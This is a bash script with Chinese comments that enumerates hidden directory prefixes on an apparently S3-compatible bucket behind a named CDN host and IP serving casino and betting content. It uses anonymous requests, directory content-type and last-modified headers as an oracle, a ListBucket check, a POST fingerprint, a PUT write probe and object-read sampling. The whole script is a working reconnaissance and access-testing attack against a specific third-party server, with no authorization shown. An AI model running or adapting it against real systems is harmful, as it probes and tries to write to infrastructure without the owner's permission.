#!/usr/bin/env bash
# 对象桶匿名目录前缀枚举（application/x-directory + last-modified oracle）
# 前置：零凭据、零 Cookie；只读，禁止 PUT/DELETE/ACL（写探针只做一次且用不可冲突的键）
set -u
HOST=v3.bundlecdn.com
IP=194.67.193.215            # 第二入口：v3.distcdn.net -> 194.67.193.128
PREFIX=/b02632/plain
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

probe(){  # $1 = 相对前缀（注意尾部斜杠）
  curl -sk --noproxy '*' -A "$UA" --resolve "$HOST:443:$IP" --max-time 15 \
       -D - -o /dev/null "https://$HOST$PREFIX/$1" \
    | tr -d '\r' | grep -Ei '^(HTTP/|content-type|content-length|last-modified|etag|access-control-allow-origin)'
  echo '---'
}

# ① 阳性基线：桶根前缀
probe ''
# 期望：
#   HTTP/2 200
#   content-type: application/x-directory; charset=UTF-8
#   content-length: 0
#   etag: "d41d8cd98f00b204e9800998ecf8427e"
#   last-modified: Mon, 24 Feb 2025 12:04:35 GMT
#   access-control-allow-origin: *

# ② 阴性对照（本手法的成立前提）：不存在的前缀必须 403 AccessDenied
probe 'zzz-random-9911/'
probe 'admin/'
# 期望：HTTP/2 403 + content-type: application/xml + 263B <Error><Code>AccessDenied</Code>
# 若随机前缀也返回 200 application/x-directory ⇒ 桶是通配兜底，oracle 不成立，立即收手

# ③ 枚举功能前缀：每个 200 即前缀真实存在，并泄露其创建/更新时间
for p in casino/ billing/ freemoney/ betting/ bonus/app-install/ banners/ \
         casino/providers-btn/ casino/last-wins.1/ casino/qabs.1/; do probe "$p"; done
# 本实例实测值（各家不同，仅作对照样例）：
#   casino/                last-modified: Fri, 07 Mar 2025 10:30:10 GMT
#   billing/               last-modified: Tue, 18 Mar 2025 12:08:55 GMT
#   freemoney/             last-modified: Fri, 14 Mar 2025 12:27:29 GMT
#   betting/               last-modified: Tue, 08 Apr 2025 09:47:15 GMT
#   bonus/app-install/     last-modified: Wed, 06 Aug 2025 15:38:02 GMT
#   banners/               last-modified: Mon, 06 Jul 2026 10:27:45 GMT
#   casino/providers-btn/  last-modified: Tue, 20 May 2025 08:50:30 GMT

# ④ 边界：ListBucket 是否可用
curl -sk --noproxy '*' --resolve "$HOST:443:$IP" -D - -o /dev/null "https://$HOST$PREFIX?list-type=2"
# 期望 403 AccessDenied（无 ListBucket ⇒ 拿不到对象键清单，影响面就此封顶）

# ⑤ 确证是 S3 兼容对象网关（而非普通静态目录）
curl -sk --noproxy '*' --resolve "$HOST:443:$IP" -X POST -D - -o /dev/null "https://$HOST$PREFIX/"
# 期望 405 MethodNotAllowed + allow: HEAD, DELETE, GET, PUT

# ⑥ 写权限无害探针（只验一次；键名带随机数，不覆盖既有对象）
K="probe-$(date +%s)-$RANDOM.txt"
curl -sk --noproxy '*' --resolve "$HOST:443:$IP" -X PUT --data-binary 'probe' \
     -D - -o /dev/null "https://$HOST$PREFIX/$K"
curl -sk --noproxy '*' --resolve "$HOST:443:$IP" -o /dev/null -w '%{http_code}\n' "https://$HOST$PREFIX/$K"
# 期望：PUT 403 AccessDenied + 回读 403（未落地，无需清理）

# ⑦ 对象级可读性抽样（证明 200 不是空壳）
# curl -sk --noproxy '*' --resolve "$HOST:443:$IP" -D - -o /dev/null \
#   "https://$HOST$PREFIX/casino/qabs.1/providers-v2.svg"          # 200 image/svg+xml, accept-ranges: bytes
# curl -sk --noproxy '*' --resolve "$HOST:443:$IP" -o /dev/null -w '%{http_code} %{size_download}\n' \
#   "https://$HOST$PREFIX/bonus/app-install/guide-android-v2.MP4" # 200 2726142

# ── 判据汇总 ─────────────────────────────────────────────
# 成立：存在前缀 200/x-directory + 真实 last-modified；随机前缀 403 AccessDenied；第二入口结果一致
# 证伪：随机前缀也 200 x-directory（通配兜底），或所有前缀都 403
# 失败常见原因：--noproxy 缺失 / 未 --resolve / 用 HEAD / 前缀拼写或尾斜杠错误 / 该桶已开 Block Public Access